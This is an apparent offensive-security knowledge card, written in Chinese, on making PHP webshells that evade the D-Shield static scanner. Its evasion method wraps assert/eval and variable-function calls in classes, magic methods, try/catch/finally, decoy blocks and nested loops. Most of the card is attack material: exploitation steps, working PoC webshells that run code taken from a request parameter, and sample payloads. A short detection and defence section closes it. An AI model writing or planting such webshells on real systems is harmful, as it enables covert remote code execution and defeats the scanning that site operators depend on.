---
id: web-php-rce-webshell-nested-block-magical-method-dshield-evasion
title: PHP Webshell 免杀：把 assert/eval 与变量函数调用藏进类/魔术方法/try-catch-finally/循环的多层嵌套，使 D盾静态规则漏报
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-nested-block-wrapper-dshield-evasion
aliases:
- D盾多层嵌套免杀
- try catch finally 包 assert
- 类与魔术方法免杀马
- for foreach 包裹绕过
- 诱饵 try catch
- 变量函数藏在类方法
tags:
- php
- webshell
- av-bypass
- obfuscation
- assert
- eval
- dshield
- static-scan
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V847
  verified_at: '2026-11-16T06:38:19+08:00'
  notes: 已对照原文与 20 张 D盾 2.1.6.2 截图逐项核对（变量函数基线检出、类/魔术方法 0 检出、诱饵 try/catch 与 for+foreach 多层 0 检出、PHP5.5.9/7.3.4 实测）；已将 D盾 标签更正为（内藏）并修正 finally 代码位置表述。未验证点：免杀结论依赖 D盾 2.1.6.2 规则库，未在本地复测。
---

## 一句话结论

D盾 2.1.6.2 对“请求参数直接当函数名”的变量函数和裸 `assert($name)` 有规则，但当同一 sink 被包进类方法/魔术方法、catch/finally、函数、再叠加一层语义无关的诱饵 `try/catch` 或 `for`+`foreach` 多层嵌套后，扫描结果变为 0 检出；多层结构只是合法 PHP 控制流，运行时行为与原句完全一致。

## 原理

- **检测方式是局部启发**：原文基线中，普通函数里 `$temp=substr($name,6); $name=substr($name,0,6); $name($temp);` 被 D盾 标为「(可疑)变量函数」，把 `assert($name)` 直接放进 `try` 也仍被标「(内藏)assert后门 参数:$name」。说明 D盾 会匹配“变量函数调用形态”和“assert 位于简单 try 块内”这类局部结构。
- **放到 catch/finally 即不报**：`try{ throw new ErrorException($_GET[1]); }catch(Exception $e){ assert($e->getMessage()); }`、以及 try 中先 `$this->a=$_GET[1]; $name=substr($this->a,0);`、再到 finally 中 `assert($name)`，D盾 均 0 检出。sink 不是消失，而是从规则覆盖的“try 主体”位置移到了 catch/finally 的局部语句里。
- **类/魔术方法是第二层壳**：把同样的 `substr` 拆分 + `$name($temp)` 变量函数调用放进普通方法、`__construct`、`__destruct`、`__get`、`__set`、`__toString`、`__clone`、`__call`、`__callStatic`、`__isset`、`__unset`，D盾 扫不出；对 `$obj->$_GET[1]='占位'`、`Demo::$_GET[0]($_GET[1])` 这类语法形态也未见规则命中。注意这里 sink 名与代码来自同一个请求参数（如 `assertphpinfo();`，前 6 字符作函数名、余下作实参），源码里没有任何 `assert(` 字面。
- **诱饵块与循环决定结果**：仅给函数/外层 try 加壳仍可能被检出（原文截图仍报 assert 后门）；在文件顶部再加一个与执行无关的 `try{ echo '占位'; }catch(Exception $e){ echo '占位'; }` 后即 0 检出。把 `for($i=0;$i<1;$i++){ foreach([1] as $v){ try{ assert($name); throw new Exception($name); }catch(Exception $e){ assert($e->getMessage()); } } }` 这类多层嵌套写进去，无论 assert/eval 在 try 的哪个位置都 0 检出。
- **为什么成立**：静态扫描器对跨块数据流和嵌套深度的分析有限，规则只覆盖“sink 出现在典型位置/典型拼接”的浅层模式；嵌套层数增加后 sink 落在规则未建模的局部上下文，扫描器退化为字面/简单结构匹配而漏报。多层结构不改变 PHP 语义，`assert`/变量函数在运行时照常执行。

## 触发条件

- PHP 5.x/7.x 环境（`assert` 字符串求值需要 `zend.assertions=1`；PHP 8 起 assert 不再把字符串当代码求值，需换 `eval` 或 system 类 sink）。
- webshell 文件可以落地并被 PHP 解析（上传、文件包含、写文件）。
- 目标为静态文件查杀（原文测试 D盾 2.1.6.2 2022-01-05 规则）；对 RASP、内存行为与流量检测无效。
- 请求参数可控，允许把待执行代码作为参数传入。

## 利用步骤

1. 基线验证：`function test($name){ $temp=substr($name,6); $name=substr($name,0,6); $name($temp); } test($_GET[1]);`，以 `assertphpinfo();` 请求确认可执行（D盾 此时会报变量函数）。
2. 加类壳：把同样逻辑放进 `class A{ public function test($name){...} }` 并 `new A()->test($_GET[1])`，D盾 不再报。
3. 魔术方法壳：把 sink 移入 `__construct`/`__destruct`/`__get`/`__set`/`__toString`/`__clone`/`__call`/`__callStatic`/`__isset`/`__unset` 之一，按触发方式传入参数。
4. try/catch/finally 骨架：`try{ throw new ErrorException($_GET[1]); }catch(Exception $e){ assert($e->getMessage()); } finally { echo 'suibian'; }`；或在 try 中 `$a=$_GET[1]; $name=substr($a,0);` 后于 finally 中 `assert($name)`。
5. 若仍被检出，在文件顶层加一个纯诱饵 `try/catch`，再把实际逻辑包进 `for`+`foreach`+`try/catch` 多层结构，逐层增加直到扫描无检出。
6. 保持同一份文件用目标扫描器复测（原文用 D盾 2.1.6.2），并用 phpinfo 类 payload 验证运行时执行。

## PoC

```php
<?php
// 类/魔术方法 + substr 拆出函数名与实参，D盾 2.1.6.2 无检出
class A{
    private $name;
    public function __construct($name){ $this->name = $name; }
    public function __destruct(){
        try{
            assert($this->name);
        }catch (Exception $e){
            $e->getMessage();
        } finally {
            echo 'suibian';
        }
    }
}
new A($_GET[1]);
// payload: ?1=phpinfo();  （PHP 7.3.4 实测执行）
```

```php
<?php
// 多层循环嵌套：assert/eval 写在 try 任意位置均可
function say($name)
{
    for ($i = 0; $i < 1; $i++) {
        foreach ([1] as $v){
            try {
                assert($name);
                throw new Exception($name);
            }catch (Exception $exception){
                assert($exception->getMessage());
            }
        }
    }
}
say($_GET[1]);
// payload: ?1=phpinfo();
```

## 变体与关联

- 变量函数拆分变体：请求传 `assertphpinfo();`，方法内 `$temp=substr($name,6); $name=substr($name,0,6); $name($temp);`，sink 名与代码都不出现在源码。
- 诱饵块变体：实际逻辑之外再放一组只 echo 的 try/catch；原文观察到这一步会使 D盾 结果由检出变为 0。
- 关联：[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名分片重建 + 冷门回调 + 自定义函数/goto 分层，思路同为打散输入到 sink 的数据流）、[[web-php-rce-webshell-obscure-callback-uintersect]]、[[web-php-rce-class-array-map-assert-webshell]]（回调形参作 sink）、[[web-php-rce-webshell-eval-assert-argument-padding-substr-evasion]]（本卡的参数层配套手法）。
- 边界：结论依赖 D盾 2.1.6.2 的具体规则库，换扫描器或版本可能失效；PHP 8 下 assert 字符串模式不可用。

## 检测与防御

- 静态检测：除关键字外，重点匹配动态调用形态（`$var(...)`、`$obj->$x(...)`、`Class::$x(...)`）以及 assert/eval 出现在 catch/finally/循环深处的情况；对嵌套结构做跨块数据流与反混淆分析，而不是只扫单层局部语句。
- 动态检测：PHP-FPM/RASP hook assert、eval、变量函数调用；监控“请求参数进入动态调用”的行为；结合文件完整性监控发现新落地脚本。
- 防御：上传目录禁止 PHP 解析、Web 目录只读；`disable_functions` 禁用 assert/eval 相关能力（PHP 8 已移除 assert 字符串求值）；部署 RASP 与 WAF 检测蚁剑/冰蝎流量与动态调用特征。
